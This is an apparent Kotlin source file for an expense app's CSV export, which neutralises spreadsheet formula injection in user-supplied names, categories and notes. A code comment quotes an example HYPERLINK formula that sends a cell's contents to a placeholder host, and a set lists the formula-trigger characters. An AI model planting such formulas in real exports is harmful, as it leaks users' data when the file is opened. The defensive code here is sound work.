package com.expenser.app.data.backup

import com.expenser.app.data.model.entryLabel
import com.expenser.app.data.model.loanLedger
import kotlin.math.abs

/**
 * Renders transactions and loan entries as spreadsheet-friendly CSV (export only, not
 * restored). A loan entry's Name is the person, its Category "Borrowed & lent" and its
 * Type what happened: Borrowed, Returned, Lent or Got back.
 */
object CsvExport {

    private const val HEADER = "Date,Name,Amount,Category,Type,Note"

    /**
     * Characters that make Excel, Sheets and LibreOffice read a cell as a formula rather
     * than text. A name like `=HYPERLINK("http://x?d="&A1,"click")` would otherwise run
     * when the export is opened - the file is data this app wrote, but the *contents* are
     * not: a transaction name can arrive from an imported backup someone else supplied.
     */
    private val FORMULA_TRIGGERS = setOf('=', '+', '-', '@', '\t', '\r')

    const val LOANS_CATEGORY = "Borrowed & lent"

    /** One CSV line before quoting; [name] and [category] and [note] are user text. */
    private class Row(val date: String, val name: String, val amountMinor: Long, val category: String, val type: String, val note: String?)

    fun transactionsToCsv(data: BackupData): String {
        val categoryName = data.categories.associate { it.id to it.name }
        val transactions = data.transactions.map { t ->
            Row(t.date, t.name, t.amountMinor, categoryName[t.categoryId] ?: "", t.type.name, t.note)
        }
        val people = data.loans?.people.orEmpty().associateBy { it.id }
        // Each entry is labelled by the side it was recorded against, as in the app's history.
        val byPerson = data.loans?.entries.orEmpty().groupBy { it.personId }
        val loans = byPerson.flatMap { (personId, entries) ->
            val person = people[personId] ?: return@flatMap emptyList()
            val sideAt = loanLedger(entries)?.sideAt.orEmpty()
            entries.map { e ->
                Row(e.date, person.name, e.amountMinor, LOANS_CATEGORY, entryLabel(sideAt[e.id] ?: person.direction, e.direction), e.note)
            }
        }
        return buildString {
            append(HEADER).append('\n')
            (transactions + loans)
                .sortedWith(compareByDescending<Row> { it.date }.thenBy { it.name.lowercase() })
                .forEach { r ->
                    val row = listOf(
                        // Generated values: an ISO date, a fixed-point decimal and a type
                        // name. Their shape is ours, so they pass through as literals -
                        // notably the amount, which starts with '-' when negative and has
                        // to stay a number the spreadsheet can total.
                        field(r.date),
                        userField(r.name),
                        minorToDecimal(r.amountMinor),
                        userField(r.category),
                        field(r.type),
                        userField(r.note ?: ""),
                    )
                    append(row.joinToString(",")).append('\n')
                }
        }
    }

    /** 1250 -> "12.50", -5 -> "-0.05". Plain decimal, no locale grouping. */
    fun minorToDecimal(minor: Long): String {
        val sign = if (minor < 0) "-" else ""
        val absolute = abs(minor)
        return "$sign${absolute / 100}.${(absolute % 100).toString().padStart(2, '0')}"
    }

    /** CSV-quote a value whose content this app controls. */
    private fun field(value: String): String =
        if (value.any { it == ',' || it == '"' || it == '\n' || it == '\r' }) {
            "\"${value.replace("\"", "\"\"")}\""
        } else {
            value
        }

    /**
     * CSV-quote a user-supplied value, and disarm it if it opens with a [FORMULA_TRIGGERS]
     * character: prefix an apostrophe and always quote, which is what tells a spreadsheet
     * to treat the cell as text. Some readers show that apostrophe, which is the visible
     * cost of the cell not executing. Safe to alter the text here because CSV is
     * export-only - restores go through the JSON backup, which is left byte-exact.
     */
    private fun userField(value: String): String =
        if (value.firstOrNull() in FORMULA_TRIGGERS) {
            "\"'${value.replace("\"", "\"\"")}\""
        } else {
            field(value)
        }
}
